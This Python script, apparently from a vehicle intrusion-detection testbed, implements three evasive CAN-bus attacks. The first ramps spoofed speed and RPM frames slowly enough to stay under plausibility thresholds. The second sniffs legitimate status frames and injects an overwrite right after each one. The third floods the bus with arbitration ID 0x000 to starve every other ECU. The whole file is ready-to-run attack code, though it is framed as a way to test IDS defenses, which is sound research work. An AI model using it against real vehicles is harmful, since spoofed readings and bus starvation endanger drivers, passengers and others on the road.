"""
Stealth & Advanced CAN Attacker Variants.

Implements realistic, evasive attack patterns designed to test IDS defenses:
    1. Gradual Ramp (Creep Attack):
       - Modulates speed gradually (+1 km/h per step) to stay strictly below
         the rate-of-change plausibility thresholds (e.g. MAX_SPEED_CHANGE).
    2. Shadow / Synchronized Injection:
       - Sniffs legitimate frames and injects immediately after (within 1-3 ms),
         attempting to mask timing footprint from frequency detectors.
    3. Arbitration Domination (Priority Starvation / ID 0x000):
       - Transmits highest-priority arbitration ID (0x000) to win every bus
         arbitration round and starve legitimate lower-priority messages.

Usage:
    python stealth_attacker.py --mode ramp --target-speed 180
    python stealth_attacker.py --mode shadow
    python stealth_attacker.py --mode starvation
"""

import argparse
import time
import can

from config import CHANNEL, INTERFACE, VEHICLE_STATUS_ID, VEHICLE_STATUS_PERIOD_S


def run_ramp(bus: can.BusABC, target_speed: int = 180, step: int = 1, delay_s: float = VEHICLE_STATUS_PERIOD_S):
    """Gradually ramp speed to evade rate-of-change plausibility checks."""
    print(f"[STEALTH ATTACK] Mode: Gradual Ramp → Target {target_speed} km/h (step: +{step} km/h every {delay_s}s)")
    current_speed = 0

    while current_speed <= target_speed:
        rpm = 3000 + (current_speed * 10)
        msg = can.Message(
            arbitration_id=VEHICLE_STATUS_ID,
            data=[
                current_speed & 0xFF,
                rpm & 0xFF,
                (rpm >> 8) & 0xFF,
                0x00, 0xDE, 0xAD, 0xBE, 0xEF
            ],
            is_extended_id=False
        )
        bus.send(msg)
        print(f"  [Ramp] Injected Speed={current_speed:3d} km/h | RPM={rpm:5d}")
        current_speed += step
        time.sleep(delay_s)

    print(f"Target speed {target_speed} km/h reached. Holding...")
    while True:
        rpm = 3000 + (target_speed * 10)
        msg = can.Message(
            arbitration_id=VEHICLE_STATUS_ID,
            data=[
                target_speed & 0xFF,
                rpm & 0xFF,
                (rpm >> 8) & 0xFF,
                0x00, 0xDE, 0xAD, 0xBE, 0xEF
            ],
            is_extended_id=False
        )
        bus.send(msg)
        time.sleep(delay_s)


def run_shadow(bus: can.BusABC, spoof_speed: int = 160):
    """Inject immediately upon observing a legitimate frame."""
    print(f"[STEALTH ATTACK] Mode: Shadow Injection (Sniff & Immediate Overwrite with Speed={spoof_speed} km/h)")
    rpm = 3000 + (spoof_speed * 10)

    while True:
        rx = bus.recv(timeout=1.0)
        if rx and rx.arbitration_id == VEHICLE_STATUS_ID:
            # Inject shadow frame immediately
            shadow_msg = can.Message(
                arbitration_id=VEHICLE_STATUS_ID,
                data=[
                    spoof_speed & 0xFF,
                    rpm & 0xFF,
                    (rpm >> 8) & 0xFF,
                    0x00, 0xCA, 0xFE, 0xBA, 0xBE
                ],
                is_extended_id=False
            )
            bus.send(shadow_msg)
            print(f"  [Shadow] Intercepted legit frame -> Injected overwrite Speed={spoof_speed} km/h")


def run_starvation(bus: can.BusABC, flood_rate_hz: int = 500):
    """Flood bus with highest priority ID 0x000 to win arbitration over all ECUs."""
    print(f"[STEALTH ATTACK] Mode: Priority Starvation (Arbitration ID 0x000 @ {flood_rate_hz} Hz)")
    delay = 1.0 / flood_rate_hz
    msg = can.Message(
        arbitration_id=0x000,
        data=[0x00] * 8,
        is_extended_id=False
    )
    count = 0
    while True:
        bus.send(msg)
        count += 1
        if count % 250 == 0:
            print(f"  [Starvation] Sent {count} high-priority frames (ID 0x000)")
        time.sleep(delay)


def run(channel=CHANNEL, interface=INTERFACE, mode='ramp', target_speed=180):
    bus = can.interface.Bus(channel=channel, interface=interface)
    try:
        if mode == 'ramp':
            run_ramp(bus, target_speed=target_speed)
        elif mode == 'shadow':
            run_shadow(bus, spoof_speed=target_speed)
        elif mode == 'starvation':
            run_starvation(bus)
        else:
            print(f"Unknown mode: {mode}")
    except KeyboardInterrupt:
        print(f"\nStealth attacker ({mode}) stopped.")
    finally:
        bus.shutdown()


if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='Advanced Stealth CAN Attacker')
    parser.add_argument('--channel', default=CHANNEL)
    parser.add_argument('--interface', default=INTERFACE)
    parser.add_argument('--mode', choices=['ramp', 'shadow', 'starvation'], default='ramp')
    parser.add_argument('--target-speed', type=int, default=180)
    args = parser.parse_args()

    run(channel=args.channel, interface=args.interface, mode=args.mode, target_speed=args.target_speed)
